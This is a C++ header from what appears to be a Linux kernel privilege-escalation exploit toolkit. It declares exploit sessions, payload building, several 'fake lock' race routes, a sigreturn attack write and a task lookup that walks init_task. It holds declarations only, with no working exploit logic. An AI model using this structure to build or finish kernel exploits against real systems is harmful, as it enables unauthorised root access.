#ifndef LSPRIVILEGE_ROUTE_API_HPP
#define LSPRIVILEGE_ROUTE_API_HPP

#include <array>
#include <cstdint>
#include "support/status.hpp"
#include <sys/select.h>

#include "memory/payload_builder.h"
#include "route/route_status.h"

namespace lsprivilege::session {
    struct ExploitSession;
} // namespace lsprivilege::session

namespace lsprivilege::route {
    void fdset_put_word(fd_set *set, int32_t word, uint64_t value);

    uint64_t fdset_get_word(const fd_set *set, int32_t word);

    void reserve_standard_io(void);

    /* Read-only view of the process-global stdio backups taken by
     * reserve_standard_io(); routes that replace fds 0..2 restore from it. */
    [[nodiscard]] const std::array<int32_t, 3> &standard_io_backup_snapshot(void);

    RouteStatus do_pselect_fake_lock_route(const lsprivilege::memory::WriteRequest *request);

    RouteStatus do_tcp_fake_lock_route(const lsprivilege::memory::WriteRequest *request);

    RouteStatus do_kernel5_fake_lock_route(const lsprivilege::memory::WriteRequest *request);

    RouteStatus do_sigreturn_fake_lock_route(const lsprivilege::memory::WriteRequest *request);

    /* Backend-directed race for the sigreturn middleware: the custom waiter
     * entry keeps the generic waiter_thread unchanged (cmp_disasm). */
    Status sigreturn_attack_write(lsprivilege::session::ExploitSession &session,
                                  const lsprivilege::memory::WriteRequest &request);

    /* Runtime image address of a profile-relative offset, and the kernel
     * address predicate used by the sigreturn stage guards. */
    [[nodiscard]] uintptr_t sigreturn_image_address(uint64_t image_offset);

    [[nodiscard]] bool sigreturn_is_kernel_address(uintptr_t value);

    /* Find a task by pid through the open channel (init_task.tasks walk). */
    [[nodiscard]] uintptr_t sigreturn_find_task(pid_t pid);
} // namespace lsprivilege::route

#endif
